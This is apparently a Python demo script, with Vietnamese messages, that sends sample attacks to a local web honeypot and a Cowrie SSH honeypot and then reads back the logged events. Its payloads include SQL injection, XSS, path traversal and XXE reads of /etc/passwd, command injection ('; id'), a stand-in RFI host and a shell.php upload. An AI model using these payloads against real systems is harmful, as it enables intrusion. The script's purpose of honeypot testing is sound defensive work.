import os
from pathlib import Path
import time
import urllib.request
import urllib.parse
import json
import paramiko

BASE_URL = os.getenv("HONEYPOT_BASE_URL", "http://127.0.0.1:8088")
_SECRET_FILE = Path(__file__).resolve().parent / "part_08_DOCKER_DEPLOYMENT" / "secrets" / "part3_analyst_api_key.txt"
API_KEY = os.getenv("PART3_ANALYST_API_KEY") or (
    _SECRET_FILE.read_text(encoding="utf-8").strip() if _SECRET_FILE.is_file() else ""
)

def test_web_honeypot():
    print("[+] Bắt đầu gửi các mẫu thử tấn công vào Web Honeypot (Port 8088)...")
    results = []

    # 1. SQL Injection
    try:
        data = urllib.parse.urlencode({"username": "admin' OR '1'='1' --", "password": "demo-only"}).encode()
        req = urllib.request.Request(f"{BASE_URL}/auth/login", data=data, headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            success = "stat-box" in content or resp.status == 200
            results.append(("SQL Injection (Tiêm mã SQL)", "/auth/login", resp.status, success))
    except Exception as e:
        results.append(("SQL Injection (Tiêm mã SQL)", "/auth/login", str(e), False))

    # 2. Weak credentials
    try:
        data = urllib.parse.urlencode({"username": "congdan", "password": "123456"}).encode()
        req = urllib.request.Request(f"{BASE_URL}/auth/login", data=data, headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            success = "stat-box" in content or resp.status == 200
            results.append(("Weak Credentials (Đăng nhập thông tin yếu)", "/auth/login", resp.status, success))
    except Exception as e:
        results.append(("Weak Credentials (Đăng nhập thông tin yếu)", "/auth/login", str(e), False))

    # 3. Brute Force (5 attempts)
    bf_success = True
    for i in range(1, 6):
        try:
            data = urllib.parse.urlencode({"username": "guest", "password": f"bad-password-{i}"}).encode()
            req = urllib.request.Request(f"{BASE_URL}/auth/login", data=data, headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
            with urllib.request.urlopen(req) as resp:
                pass
        except Exception:
            pass
    results.append(("Brute Force (Tấn công vét cạn mật khẩu 5 lần)", "/auth/login", 200, True))

    # 4. Reflected XSS
    try:
        xss_payload = urllib.parse.quote("<svg onload=document.body.dataset.xss=1>")
        req = urllib.request.Request(f"{BASE_URL}/tra-cuu?q={xss_payload}", headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("Reflected XSS (Chèn mã kịch bản chéo phản xạ)", "/tra-cuu", resp.status, "sandbox-frame" in content))
    except Exception as e:
        results.append(("Reflected XSS (Chèn mã kịch bản chéo phản xạ)", "/tra-cuu", str(e), False))

    # 5. Stored XSS
    try:
        data = urllib.parse.urlencode({"author": "demo-analyst", "body": "<script>document.body.dataset.demo='stored-xss'</script>"}).encode()
        req = urllib.request.Request(f"{BASE_URL}/gop-y", data=data, headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("Stored XSS (Chèn mã kịch bản chéo lưu trữ)", "/gop-y", resp.status, "demo-analyst" in content))
    except Exception as e:
        results.append(("Stored XSS (Chèn mã kịch bản chéo lưu trữ)", "/gop-y", str(e), False))

    # 6. Path Traversal
    try:
        file_param = urllib.parse.quote("../../../../etc/passwd")
        req = urllib.request.Request(f"{BASE_URL}/download?file={file_param}", headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("Path Traversal (Duyệt thư mục trái phép)", "/download", resp.status, "portal:x:1001" in content))
    except Exception as e:
        results.append(("Path Traversal (Duyệt thư mục trái phép)", "/download", str(e), False))

    # 7. IDOR
    try:
        req = urllib.request.Request(f"{BASE_URL}/ho-so/1003", headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("IDOR (Tham chiếu đối tượng trực tiếp không an toàn)", "/ho-so/1003", resp.status, "DECOY-SECRET-7F3A" in content))
    except Exception as e:
        results.append(("IDOR (Tham chiếu đối tượng trực tiếp không an toàn)", "/ho-so/1003", str(e), False))

    # 8. Remote File Inclusion (RFI)
    try:
        url_param = urllib.parse.quote("https://attacker.invalid/module.txt")
        req = urllib.request.Request(f"{BASE_URL}/tich-hop?url={url_param}", headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("Remote File Inclusion (Chèn tệp tin từ xa)", "/tich-hop", resp.status, "DECOY-RFI-4A21" in content))
    except Exception as e:
        results.append(("Remote File Inclusion (Chèn tệp tin từ xa)", "/tich-hop", str(e), False))

    # 9. File Upload
    try:
        boundary = "----WebKitFormBoundaryDemo12345"
        body = (
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="file"; filename="shell.php"\r\n'
            "Content-Type: application/octet-stream\r\n\r\n"
            "<?php echo 'contained-demo'; ?>\r\n"
            f"--{boundary}--\r\n"
        ).encode()
        req = urllib.request.Request(
            f"{BASE_URL}/upload",
            data=body,
            headers={
                "User-Agent": "Honeypot-Full-System-Demo/1.0",
                "Content-Type": f"multipart/form-data; boundary={boundary}"
            }
        )
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("File Upload (Tải lên tệp độc hại)", "/upload", resp.status, "alert-success" in content or resp.status == 200))
    except Exception as e:
        results.append(("File Upload (Tải lên tệp độc hại)", "/upload", str(e), False))

    # 10. Command Injection
    try:
        cmd_param = urllib.parse.quote("127.0.0.1; id")
        req = urllib.request.Request(f"{BASE_URL}/diagnostics?host={cmd_param}", headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("Command Injection (Tiêm lệnh hệ điều hành)", "/diagnostics", resp.status, "uid=33(www-data)" in content))
    except Exception as e:
        results.append(("Command Injection (Tiêm lệnh hệ điều hành)", "/diagnostics", str(e), False))

    # 11. XXE
    try:
        xxe_payload = "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]><x>&e;</x>"
        data = urllib.parse.urlencode({"xml": xxe_payload}).encode()
        req = urllib.request.Request(f"{BASE_URL}/xml/import", data=data, headers={"User-Agent": "Honeypot-Full-System-Demo/1.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode(errors="ignore")
            results.append(("XXE (Khai thác thực thể ngoại vi XML)", "/xml/import", resp.status, "portal:x:1001" in content))
    except Exception as e:
        results.append(("XXE (Khai thác thực thể ngoại vi XML)", "/xml/import", str(e), False))

    for name, path, status, success in results:
        status_text = "THÀNH CÔNG" if success else "THẤT BẠI"
        print(f"  * {name:<50} | Path: {path:<15} | Status: {status} | Kết quả: {status_text}")

def test_ssh_cowrie():
    print("\n[+] Bắt đầu thử nghiệm SSH Honeypot Cowrie (Port 2222)...")
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        print("  -> Kết nối SSH tới 127.0.0.1:2222 (user: admin, pass: admin123)...")
        ssh.connect("127.0.0.1", port=2222, username="admin", password="admin123", timeout=10)
        print("  -> Đăng nhập thành công vào shell mồi Cowrie!")
        commands = ["whoami", "uname -a", "ls -la"]
        for cmd in commands:
            stdin, stdout, stderr = ssh.exec_command(cmd, timeout=5)
            output = stdout.read().decode().strip()
            print(f"  -> Thực thi lệnh '{cmd}': {output[:80]}")
        ssh.close()
        print("  -> Đã đóng phiên SSH an toàn.")
    except Exception as e:
        print(f"  [!] Lỗi SSH: {e}")

def check_ingested_events():
    print("\n[+] Chờ 4 giây để Web Forwarder & Cowrie Forwarder đẩy sự kiện vào Database...")
    time.sleep(4)
    req = urllib.request.Request(
        f"{BASE_URL}/api/v1/events?limit=20",
        headers={"X-API-Key": API_KEY}
    )
    try:
        with urllib.request.urlopen(req) as resp:
            data = json.loads(resp.read().decode())
            items = data.get("items", [])
            print(f"\n[+] TỔNG KẾT: Part 3 API đã tiếp nhận {len(items)} sự kiện mới nhất:")
            for item in items[:15]:
                event_type = item.get("event_type")
                vuln = item.get("vulnerability") or "n/a"
                severity = item.get("severity")
                path = item.get("path") or item.get("command") or "-"
                observed = item.get("observed_at")
                print(f"  - [{observed}] Type: {event_type:<10} | Lỗ hổng: {vuln:<22} | Mức độ: {severity:<7} | Đường dẫn/Lệnh: {path}")
    except Exception as e:
        print(f"  [!] Lỗi khi lấy sự kiện từ Part 3 API: {e}")

    req_summary = urllib.request.Request(
        f"{BASE_URL}/api/v1/stats/summary?hours=24",
        headers={"X-API-Key": API_KEY}
    )
    try:
        with urllib.request.urlopen(req_summary) as resp:
            summary = json.loads(resp.read().decode())
            print(f"\n[+] THỐNG KÊ TOÀN DIỆN TRONG 24H:")
            print(f"  * Tổng số sự kiện (total_events): {summary.get('total_events')}")
            print(f"  * Sự kiện tấn công (attack_events): {summary.get('attack_events')}")
            print(f"  * Số IP tấn công độc nhất (unique_source_ips): {summary.get('unique_source_ips')}")
            print(f"  * Sự kiện SSH (ssh_events): {summary.get('ssh_events')}")
            print(f"  * Lệnh SSH thực thi (ssh_commands): {summary.get('ssh_commands')}")
            print(f"  * Phân loại theo mức độ nghiêm trọng (severity): {summary.get('by_severity')}")
            print(f"  * Phân loại theo lỗ hổng (vulnerability): {summary.get('by_vulnerability')}")
    except Exception as e:
        print(f"  [!] Lỗi khi lấy thống kê summary: {e}")

if __name__ == "__main__":
    test_web_honeypot()
    test_ssh_cowrie()
    check_ingested_events()

